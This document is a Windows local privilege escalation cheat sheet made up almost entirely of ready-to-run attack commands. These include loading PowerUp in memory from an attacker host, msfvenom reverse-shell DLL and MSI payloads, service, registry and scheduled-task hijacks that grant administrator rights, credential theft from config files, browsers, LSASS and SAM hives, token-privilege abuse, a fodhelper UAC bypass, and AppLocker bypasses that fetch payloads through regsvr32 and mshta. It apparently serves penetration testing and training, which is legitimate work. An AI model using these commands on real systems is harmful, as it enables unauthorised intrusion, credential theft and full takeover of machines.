# Windows Local Privilege Escalation

## Initial Checks

```powershell
# PowerUp (in-memory)
IEX (New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/PowerUp.ps1')
Invoke-AllChecks

# winPEAS
.\winPEAS.exe

# Privileges & groups
whoami /priv
whoami /groups
```

---

## Service Misconfigurations

### Unquoted Service Paths

When a service binary path contains spaces and is unquoted, Windows searches each space-delimited prefix for an executable.

```cmd
sc qc unquotedsvc
wmic service get name,pathname,startmode | findstr /i /v "c:\windows\\" | findstr /i /v """"
```

```powershell
Get-ServiceUnquoted
```

Exploit:

```bash
msfvenom -p windows/exec CMD='net localgroup administrators <USERNAME> /add' -f exe-service -o common.exe
```

```cmd
copy common.exe "C:\Program Files\Unquoted Path Service\common.exe"
sc start unquotedsvc
net localgroup administrators
```

### Writable Service Binary

```cmd
.\accesschk64.exe -wvu "C:\Program Files\File Permissions Service"
copy /y C:\temp\shell.exe "C:\Program Files\File Permissions Service\filepermservice.exe"
sc start filepermsvc
```

```powershell
Get-ModifiableServiceFile
```

### Service `binPath` Modification (`SERVICE_CHANGE_CONFIG`)

```cmd
.\accesschk64.exe -wuvc daclsvc
sc config daclsvc binpath= "net localgroup administrators <USERNAME> /add"
sc start daclsvc
```

```powershell
Get-ModifiableService
Invoke-ServiceAbuse -Name 'daclsvc' -Command 'net localgroup administrators <USERNAME> /add'
```

### Service Registry Permissions (`ImagePath`)

```powershell
Get-Acl HKLM:\System\CurrentControlSet\Services\VulnService | fl
Get-ModifiableRegistryAutoRun
```

```cmd
reg add "HKLM\System\CurrentControlSet\Services\VulnService" /v ImagePath /t REG_EXPAND_SZ /d "C:\temp\shell.exe" /f
sc start VulnService
```

---

## DLL Hijacking

Process attempts to load a missing DLL from a writable directory in its search path (detect with ProcMon: `NAME NOT FOUND` + `.dll`).

```powershell
Find-ProcessDLLHijack
Find-PathDLLHijack
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=443 -f dll -o hijackme.dll
```

```cmd
copy hijackme.dll C:\temp\hijackme.dll
sc stop dllsvc & sc start dllsvc
```

---

## AlwaysInstallElevated

If both `HKLM` and `HKCU` keys are `1`, MSI installers run as `SYSTEM`.

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```powershell
Get-RegistryAlwaysInstallElevated
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=443 -f msi -o shell.msi
```

```cmd
msiexec /quiet /qn /i C:\temp\shell.msi
```

---

## Autorun & Scheduled Tasks

### Startup Folder / Run Keys

```cmd
icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
copy shell.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\shell.exe"
```

### Scheduled Tasks

```cmd
schtasks /query /fo LIST /v | findstr /i "task name\run as\status"
copy /y shell.exe "C:\path\to\task_binary.exe"
```

```powershell
Get-ModifiableScheduledTaskFile
```

---

## Credential Hunting

### Credential Manager (`runas /savecred`)

```cmd
cmdkey /list
runas /savecred /user:<DOMAIN>\<USERNAME> "cmd.exe"
runas /savecred /user:<DOMAIN>\<USERNAME> "C:\temp\shell.exe"
```

### `Unattend.xml` & Config Files

```cmd
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattended.xml
type C:\Windows\System32\sysprep\unattend.xml
type C:\inetpub\wwwroot\web.config
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
```

```powershell
Get-UnattendedInstallFile
Get-Webconfig
Get-ApplicationHost
Get-ChildItem C:\ -Recurse -Include *.xml,*.ini,*.txt,*.config -EA SilentlyContinue | Select-String -Pattern "password|passwd|pwd" -EA SilentlyContinue
```

### Registry Autologon

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

```powershell
Get-RegistryAutoLogon
```

### GPP Passwords (SYSVOL)

```cmd
findstr /S /I cpassword \\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\*.xml
```

```bash
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
gpp-decrypt <CPASSWORD_VALUE>
```

```powershell
Get-CachedGPPPassword
```

### PowerShell History & Browser Memory

```powershell
cat (Get-PSReadlineOption).HistorySavePath
cat C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

.\SharpChrome.exe logins
.\SharpChrome.exe cookies
```

```bash
strings iexplore.DMP | grep "Authorization: Basic"
```

---

## Token Privilege Abuse

| Privilege | Abuse |
| :--- | :--- |
| `SeImpersonatePrivilege` | `.\GodPotato.exe -cmd "cmd /c whoami"`, `.\PrintSpoofer.exe -i -c cmd.exe`, `.\JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t *` |
| `SeBackupPrivilege` | `reg save HKLM\SAM C:\temp\SAM` & `reg save HKLM\SYSTEM C:\temp\SYSTEM` → `impacket-secretsdump` |
| `SeRestorePrivilege` | Overwrite `Utilman.exe` with `cmd.exe` (`takeown` + `icacls` + `copy`) → Lock screen accessibility = `SYSTEM` |
| `SeDebugPrivilege` | Dump LSASS (`.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"`) |
| `SeTakeOwnershipPrivilege` | `takeown /f C:\Windows\System32\Utilman.exe` + `icacls ... /grant administrators:F` |
| `SeLoadDriverPrivilege` | `.\eoploaddriver.exe System\CurrentControlSet\MyDriver C:\capcom.sys` → `.\exploitCapcom.exe` |

---

## UAC Bypass (`fodhelper.exe`)

```powershell
New-Item "HKCU:\software\classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\software\classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\software\classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\temp\shell.exe" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
```

---

## Weak Permissions, HiveNightmare, Kernel & BYOVD

### Weak File/Folder Permissions

```cmd
icacls "C:\Program Files\SomeApp\binary.exe"
.\accesschk64.exe -wvu "C:\Program Files\SomeApp\" /accepteula
```

### HiveNightmare / SeriousSAM (`CVE-2021-36934`)

```cmd
icacls C:\Windows\System32\config\SAM
copy C:\Windows\System32\config\SAM C:\temp\SAM
copy C:\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

### Kernel Exploits & BYOVD

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ms17-010
```

Common examples: MS15-051, MS16-032, MS17-010, CVE-2021-36934, and CVE-2022-21882.

```cmd
systeminfo | findstr "KB"
.\kdu.exe -prv 6 -ps <TARGET_PID>
```

---

## AppLocker Bypass

```powershell
Get-AppLockerPolicy -Effective -Xml
.\msbuild.exe payload.csproj
.\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe
regsvr32 /s /n /u /i:http://<ATTACKER_IP>/payload.sct scrobj.dll
mshta.exe http://<ATTACKER_IP>/payload.hta
```
